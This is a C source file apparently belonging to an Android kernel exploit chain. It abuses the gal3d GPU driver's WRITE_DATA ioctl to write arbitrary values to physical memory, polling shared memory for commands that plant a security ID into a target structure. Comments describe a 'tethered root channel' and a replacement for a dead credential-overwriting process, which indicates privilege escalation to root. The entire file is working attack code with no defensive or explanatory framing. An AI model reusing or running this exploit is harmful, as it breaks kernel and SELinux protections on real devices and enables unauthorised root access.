/* plantsrv — standalone plant server for the tethered root channel.
 * Replaces the credrW parent when it dies post-run: polls shm @8192 for
 * "PLANT <sid>" and writes the sid into the child blob at bp+4 via the
 * gal3d WRITE_DATA ioctl. bp is read from /data/local/tmp/rstate.
 * Run under a shell/adbd domain (gal3d ioctl allowed). */
#include <stdio.h>
#include <stdint.h>
#include <fcntl.h>
#include <unistd.h>
#include <string.h>
#include <stdlib.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#define I_GCHAL 0x7530
typedef struct { uint64_t in,in_sz,out,out_sz; } DR;
typedef struct {
    uint32_t command,hw,core,status; uint64_t handle;
    uint32_t pid,engine,ignore,pad;
    union { struct { uint64_t queue; } Event; uint8_t raw[0x150]; } u;
} IF;
typedef struct { uint64_t next; uint8_t iface[0x190]; } QUEUE;
static int fd; static QUEUE*q;

static int wdat(unsigned phys,unsigned val){
    memset(q,0,sizeof*q);
    IF*e=(IF*)q->iface; e->command=18;
    *(uint32_t*)(e->u.raw+0)=phys; *(uint32_t*)(e->u.raw+4)=val;
    IF t; memset(&t,0,sizeof t); t.command=15; t.u.Event.queue=(uint64_t)(uintptr_t)q;
    DR a={(uint64_t)(uintptr_t)&t,0x190,(uint64_t)(uintptr_t)&t,0x190};
    int r=ioctl(fd,I_GCHAL,&a);
    return r<0?-1:(int)t.status;
}
static void thrash(void){
    static char*m; if(!m)m=malloc(16<<20);
    if(m)for(long i=0;i<(16<<20);i+=4096)m[i]++;
}
static void plant_sid(unsigned bp,int s){
    thrash(); wdat(bp+4,s); thrash(); usleep(40000);
    thrash(); wdat(bp+4,s); thrash(); usleep(60000);
}
int main(int c,char**v){
    setbuf(stdout,0);
    fd=open("/dev/graphics/gal3d",O_RDWR); if(fd<0)fd=open("/dev/gal3d",O_RDWR);
    if(fd<0){perror("gal3d");return 1;}
    q=mmap(0,0x1000,3,0x22,-1,0); if(q==MAP_FAILED){perror("mmap");return 1;}
    unsigned bp=0;
    if(c>1) bp=strtoul(v[1],0,16);
    else { FILE*st=fopen("/data/local/tmp/rstate","r");
        if(st){char l[128]={0}; if(fgets(l,sizeof l,st)){char*p=strstr(l,"bp="); if(p)bp=strtoul(p+3,0,16);} fclose(st);} }
    if(!bp){fprintf(stderr,"no bp\n");return 1;}
    printf("plantsrv bp=%x\n",bp);
    unsigned lastp=0;
    for(;;){ usleep(80000);
        int h=open("/dev/amp/shm",O_RDONLY); char pb[1024]={0};
        if(h<0)continue;
        pread(h,pb,1023,8192); close(h);
        char*p=strstr(pb,"PLANT ");
        if(!p)continue;
        unsigned sid=strtoul(p+6,0,10);
        if(sid==lastp)continue;
        lastp=sid;
        printf("plant %u\n",sid);
        plant_sid(bp,sid);
    }
}
